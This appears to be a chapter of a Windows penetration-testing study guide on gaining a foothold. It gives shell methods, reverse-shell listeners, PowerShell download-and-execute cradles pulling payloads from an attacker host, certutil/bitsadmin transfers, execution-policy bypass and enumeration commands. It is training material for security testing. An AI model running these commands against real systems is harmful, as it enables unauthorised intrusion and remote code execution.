[◀ Prev: Web Application Attacks on Windows](05-web-attacks.md) · [🏠 Index](README.md) · [Next: Windows Privilege Escalation ▶](07-privilege-escalation.md)

---

# 06 · Initial Access — Foothold

## 6.1 Shell Access Methods — Windows

| Method | Requirement | Shell Type | Tool |
| --- | --- | --- | --- |
| WinRM (5985) | Credentials, WinRM enabled | Interactive PowerShell | evil-winrm |
| SMB PSExec | Admin credentials or hash | SYSTEM cmd shell | impacket-psexec |
| SMB WMIExec | Admin credentials or hash | User-level cmd | impacket-wmiexec |
| SMB SmbExec | Admin credentials or hash | User-level cmd | impacket-smbexec |
| RDP (3389) | Credentials, RDP enabled | Full desktop | xfreerdp / rdesktop |
| MSSQL xp_cmdshell | SA or high-priv MSSQL creds | cmd.exe as SQL svc | impacket-mssqlclient |
| Web shell | File write to webroot | cmd.exe / PowerShell | curl / browser |
| Meterpreter | Code execution via exploit | Full meterpreter | msfconsole handler |

## 6.2 Netcat / PowerShell Listeners

```bash
# Standard nc listener (Linux)
nc -lnvp 4444
rlwrap nc -lnvp 4444   # Better — adds arrow keys and history

# pwncat-cs for Windows shells
pwncat-cs -lp 4444

# Catch reverse shell and run enumeration
pwncat-cs -lp 4444
# After connection: (local) run enumerate

# PowerShell IEX download cradle — serve ps1 from Kali http server
python3 -m http.server 8000
# Victim runs:
# IEX(New-Object Net.WebClient).DownloadString('http://LHOST:8000/shell.ps1')
```

## 6.3 File Transfer to Windows Target

### PowerShell Download Methods

```bash
# PowerShell download to disk
(New-Object Net.WebClient).DownloadFile('http://LHOST:8000/file.exe',
'C:\Temp\file.exe')
Invoke-WebRequest -Uri 'http://LHOST:8000/file.exe' -OutFile 'C:\Temp\file.exe'

# PowerShell in-memory execution (no disk write)
IEX(New-Object Net.WebClient).DownloadString('http://LHOST:8000/script.ps1')
IEX(iwr -useb 'http://LHOST:8000/script.ps1')

# Base64 download string (avoids detection)
$url='http://LHOST:8000/file.exe';$out='C:\Temp\file.exe'
(New-Object Net.WebClient).DownloadFile($url,$out)
```

### SMB Server for File Transfer

```bash
# Set up Impacket SMB server on Kali
impacket-smbserver share /path/to/files -smb2support
impacket-smbserver share /path/to/files -smb2support -username user -password pass

# On Windows target — copy from SMB share
copy \\\\LHOST\\share\\file.exe C:\\Temp\\file.exe

# Or execute directly from SMB share (no disk write)

\\\\LHOST\\share\\file.exe
```

### certutil and bitsadmin (LOLBins)

```bash
certutil -urlcache -split -f http://LHOST:8000/file.exe C:\Temp\file.exe
certutil -decode encoded.b64 C:\Temp\decoded.exe

bitsadmin /transfer job http://LHOST:8000/file.exe C:\Temp\file.exe

curl http://LHOST:8000/file.exe -o C:\Temp\file.exe
```

## 6.4 Windows Shell Upgrade — Getting a Stable Shell

```bash
# If you have a basic cmd shell — upgrade to PowerShell
powershell -ep bypass

# Check PowerShell version
$PSVersionTable

# Enable script execution if restricted
Set-ExecutionPolicy Bypass -Scope Process -Force

# From basic shell, spawn meterpreter for stability
# Or use evil-winrm if WinRM is available and creds known

# Useful immediate commands after getting shell:
whoami
whoami /all                   # Shows ALL privileges and groups
whoami /priv                  # Just token privileges
net user                      # Local users
net localgroup administrators # Who is local admin
systeminfo | findstr /i 'OS Name\|OS Version\|Hostname\|Domain'
ipconfig /all
```

---

[◀ Prev: Web Application Attacks on Windows](05-web-attacks.md) · [🏠 Index](README.md) · [Next: Windows Privilege Escalation ▶](07-privilege-escalation.md)
